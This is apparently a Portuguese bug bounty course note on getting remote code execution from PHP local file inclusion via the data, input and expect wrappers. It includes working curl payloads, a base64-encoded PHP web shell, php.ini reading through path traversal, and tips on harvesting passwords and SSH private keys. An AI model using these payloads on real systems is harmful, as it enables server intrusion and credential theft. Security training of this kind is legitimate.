---
tipo: curso
notion_id: 1c3b843c69aa81adae5cdb99265a4210
fonte_url: https://app.notion.com/p/1c3b843c69aa81adae5cdb99265a4210
titulo_original: PHP Wrappers
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- File Inclusion
- File Inclusion Notes
tags_originais:
- Remote Code Execution
ultima_edicao_origem: '2025-03-27T17:41:10.479Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/File Inclusion/File Inclusion Notes/PHP Wrappers 1c3b843c69aa81adae5cdb99265a4210.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 04 - Programação e automação
papel_estudo: aula
curso: Bug Bounty Course
modulo: File Inclusion
areas_relacionadas:
- area/programacao-e-automacao
---
# PHP Wrappers

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#File Inclusion|Bug Bounty Course]]  ·  [[04 - Programação e automação/Mapa - Programação e automação|Programação e automação]]

Tags: Remote Code Execution
Página: 5

## Execução de Código Remoto através de Vulnerabilidades de Inclusão de Arquivos (LFI) em PHP

Até agora, neste módulo, temos explorado vulnerabilidades de inclusão de arquivos para divulgar arquivos locais por meio de vários métodos. A partir desta seção, começaremos a aprender como podemos usar vulnerabilidades de inclusão de arquivos para executar código nos servidores back-end e ganhar controle sobre eles.

Podemos usar muitos métodos para executar comandos remotos, cada um com um caso de uso específico, dependendo da linguagem/framework back-end e das capacidades da função vulnerável. Um método fácil e comum para ganhar controle sobre o servidor back-end é enumerar credenciais de usuários e chaves SSH, e então usar essas informações para fazer login no servidor back-end via SSH ou qualquer outra sessão remota. Por exemplo, podemos encontrar a senha do banco de dados em um arquivo como `config.php`, que pode corresponder à senha de um usuário caso ele reutilize a mesma senha. Ou podemos verificar o diretório `.ssh` em cada diretório home de usuário, e se as permissões de leitura não estiverem configuradas corretamente, podemos conseguir obter sua chave privada (`id_rsa`) e usá-la para acessar o sistema via SSH.

Além desses métodos triviais, existem maneiras de obter execução remota de código diretamente através da função vulnerável sem depender de enumeração de dados ou permissões de arquivos locais. Nesta seção, começaremos com a execução remota de código em aplicações web PHP. Vamos construir sobre o que aprendemos na seção anterior e utilizar diferentes Wrappers PHP para obter execução remota de código. Em seções futuras, aprenderemos outros métodos para obter execução remota de código que podem ser usados com PHP e outras linguagens também.

### Dados

O wrapper `data` pode ser usado para incluir dados externos, incluindo código PHP. No entanto, o wrapper `data` só está disponível se a configuração `(allow_url_include)` estiver ativada nas configurações do PHP. Então, vamos primeiro confirmar se essa configuração está ativada, lendo o arquivo de configuração do PHP através da vulnerabilidade LFI.

### Verificação das Configurações do PHP

Para isso, podemos incluir o arquivo de configuração do PHP encontrado em `/etc/php/X.Y/apache2/php.ini` para Apache ou em `/etc/php/X.Y/fpm/php.ini` para Nginx, onde X.Y é a versão instalada do PHP. Podemos começar com a versão mais recente do PHP e tentar versões anteriores se não conseguirmos localizar o arquivo de configuração. Também usaremos o filtro base64 que utilizamos na seção anterior, pois arquivos `.ini` são semelhantes a arquivos `.php` e devem ser codificados para evitar problemas. Finalmente, usaremos cURL ou Burp em vez de um navegador, pois a string de saída pode ser muito longa e devemos ser capazes de capturá-la corretamente:

```
curl "http://<SERVER_IP>:<PORT>/index.php?language=php://filter/read=convert.base64-encode/resource=../../../../etc/php/7.4/apache2/php.ini"
<!DOCTYPE html>

<html lang="en">
...SNIP...
 <h2>Containers</h2>
    W1BIUF0KCjs7Ozs7Ozs7O
    ...SNIP...
    4KO2ZmaS5wcmVsb2FkPQo=
<p class="read-more">
```

Uma vez que temos a string codificada em base64, podemos decodificá-la e buscar por `allow_url_include` para ver seu valor:

```
echo 'W1BIUF0KCjs7Ozs7Ozs7O...SNIP...4KO2ZmaS5wcmVsb2FkPQo=' | base64 -d | grep allow_url_include
```

```graphql
allow_url_include = On
```

Excelente! Vemos que temos essa opção ativada, então podemos usar o wrapper `data`. Saber como verificar a opção `allow_url_include` pode ser muito importante, pois essa opção não está habilitada por padrão e é necessária para vários outros ataques LFI, como usar o wrapper de entrada ou para qualquer ataque RFI, como veremos a seguir. Não é incomum ver essa opção habilitada, pois muitas aplicações web dependem dela para funcionar corretamente, como alguns plugins e temas do WordPress, por exemplo.

### Execução Remota de Código

Com `allow_url_include` ativado, podemos prosseguir com nosso ataque utilizando o wrapper `data`. Como mencionado anteriormente, o wrapper `data` pode ser usado para incluir dados externos, incluindo código PHP. Também podemos passar strings codificadas em base64 com `text/plain;base64`, e ele tem a capacidade de decodificá-las e executar o código PHP.

Então, nosso primeiro passo seria codificar em base64 um web shell PHP básico, da seguinte forma:

```
echo '<?php system($_GET["cmd"]); ?>' | base64
```

```
PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+Cg==
```

Agora, podemos codificar a URL da string base64 e passá-la para o wrapper `data` com `data://text/plain;base64,`. Finalmente, podemos passar comandos para o web shell com `&cmd=<COMMAND>`:

![[99 - Anexos/GDS Defence/attachments/217ceaa4-8f0b-42c8-916d-363ca2bd43f9/Untitled.png]]

Também podemos usar cURL para o mesmo ataque, da seguinte forma:

```
curl -s 'http://<SERVER_IP>:<PORT>/index.php?language=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8%2BCg%3D%3D&cmd=id' | grep uid
```

```kotlin
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### Input

Semelhante ao wrapper `data`, o wrapper `input` pode ser usado para incluir entrada externa e executar código PHP. A diferença entre o `input` e o `data` é que passamos nossa entrada para o wrapper `input` como dados de uma solicitação POST. Portanto, o parâmetro vulnerável deve aceitar solicitações POST para que esse ataque funcione. Finalmente, o wrapper `input` também depende da configuração `allow_url_include`, conforme mencionado anteriormente.

Para repetir nosso ataque anterior, mas com o wrapper `input`, podemos enviar uma solicitação POST para a URL vulnerável e adicionar nosso web shell como dados POST. Para executar um comando, passaríamos como um parâmetro GET, como fizemos no ataque anterior:

```
curl -s -X POST --data '<?php system($_GET["cmd"]); ?>' "http://<SERVER_IP>:<PORT>/index.php?language=php://input&cmd=id" | grep uid
```

```kotlin
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Nota: Para passar nosso comando como uma solicitação GET, precisamos que a função vulnerável também aceite solicitações GET (ou seja, use `$_REQUEST`). Se aceitar apenas solicitações POST, então podemos colocar nosso comando diretamente no código PHP, em vez de um web shell dinâmico (por exemplo, `<?php system('id')?>`).

### Expect

Finalmente, podemos utilizar o wrapper `expect`, que permite executar comandos diretamente através de fluxos de URL. O `expect` funciona de maneira muito semelhante aos web shells que usamos anteriormente, mas não precisamos fornecer um web shell, pois ele é projetado para executar comandos.

No entanto, o `expect` é um wrapper externo, então precisa ser manualmente instalado e habilitado no servidor back-end, embora algumas aplicações web dependam dele para sua funcionalidade principal, então podemos encontrá-lo em casos específicos. Podemos determinar se ele está instalado no servidor back-end da mesma forma que fizemos com `allow_url_include` anteriormente, mas procuraríamos por `expect` em vez disso, e se estiver instalado e habilitado, obteremos o seguinte:

```
echo 'W1BIUF0KCjs7Ozs7Ozs7O...SNIP...4KO2ZmaS5wcmVsb2FkPQo=' | base64 -d | grep expect
```

```kotlin
extension=expect
```

Como podemos ver, a palavra-chave de configuração da extensão é usada para habilitar o módulo expect, o que significa que devemos ser capazes de usá-lo para obter RCE através da vulnerabilidade LFI. Para usar o módulo expect, podemos usar o wrapper `expect://` e então passar o comando que queremos executar, da seguinte forma:

```
curl -s "http://<SERVER_IP>:<PORT>/index.php?language=expect://id"
```

```kotlin
uid=33(www-data) gid=33(www-data) groups=33(www-data
```

Como podemos ver, a execução de comandos através do módulo expect é bastante direta, pois este módulo foi projetado para execução de comandos, como mencionado anteriormente. O módulo Web Attacks também cobre o uso do módulo expect com vulnerabilidades XXE, então, se você tem um bom entendimento de como usá-lo aqui, deve estar preparado para usá-lo com XXE.

Esses são os três wrappers PHP mais comuns para executar comandos do sistema diretamente através de vulnerabilidades LFI. Também cobriremos os wrappers `phar` e `zip` em seções futuras, que podemos usar com aplicações web que permitem uploads de arquivos para obter execução remota através de vulnerabilidades LFI.
